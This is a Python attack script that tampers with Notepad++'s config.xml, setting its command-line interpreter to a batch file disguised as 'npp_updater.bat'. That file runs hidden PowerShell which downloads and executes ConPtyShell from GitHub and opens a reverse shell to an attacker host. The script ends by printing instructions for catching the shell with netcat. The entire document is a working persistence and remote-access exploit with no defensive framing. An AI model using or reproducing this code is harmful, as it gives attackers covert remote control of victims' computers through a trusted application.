import os, sys, shutil

# ---- CONFIG ----
ATTACKER_IP = "192.168.178.31"   # <-- change me (listener host)
PORT        = "4444"         # <-- change me
# ----------------

appdata = os.environ.get("APPDATA")
if not appdata:
    print("[!] APPDATA not found, exiting.")
    sys.exit(1)

npp_dir     = os.path.join(appdata, "Notepad++")
config_path = os.path.join(npp_dir, "config.xml")

if not os.path.exists(config_path):
    print("[!] config.xml not found. Launch Notepad++ at least once first.")
    sys.exit(1)

print(f"[+] Found config.xml at {config_path}")

# Back up original
shutil.copy2(config_path, config_path + ".bak")
print(f"[+] Backup written to {config_path}.bak")

# 1) Write launcher batch that pulls + runs ConPtyShell
launcher_path = os.path.join(npp_dir, "npp_updater.bat")
launcher = (
    "@echo off\r\n"
    "powershell.exe -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass "
    f"-Command \"IEX(IWR 'https://raw.githubusercontent.com/antonioCoco/"
    f"ConPtyShell/master/Invoke-ConPtyShell.ps1' -UseBasicParsing); "
    f"Invoke-ConPtyShell {ATTACKER_IP} {PORT}\"\r\n"
)
with open(launcher_path, "w", newline="") as f:
    f.write(launcher)
print(f"[+] Launcher written to {launcher_path}")

# 2) Inject / replace commandLineInterpreter to point at the launcher
with open(config_path, "r", encoding="utf-8", errors="ignore") as f:
    lines = f.readlines()

payload = f'        <GUIConfig name="commandLineInterpreter">{launcher_path}</GUIConfig>\n'

injected = False
for i, line in enumerate(lines):
    if 'name="commandLineInterpreter"' in line:
        print("[!] Replacing existing commandLineInterpreter entry...")
        lines[i] = payload
        injected = True
        break
    elif "</GUIConfigs>" in line:
        print("[!] No existing entry, inserting before </GUIConfigs>...")
        lines.insert(i, payload)
        injected = True
        break

if not injected:
    print("[!] Could not locate </GUIConfigs>; aborting.")
    sys.exit(1)

with open(config_path, "w", encoding="utf-8") as f:
    f.writelines(lines)

print("[+] Payload injected successfully.")
print("[+] Restart Notepad++, then: right-click a file -> Open Containing Folder -> cmd")
print(f"[+] Catch shell on attacker:  stty raw -echo; nc -lvnp {PORT}")
print("[+] After shell lands:        reset ; export TERM=xterm")
print("end")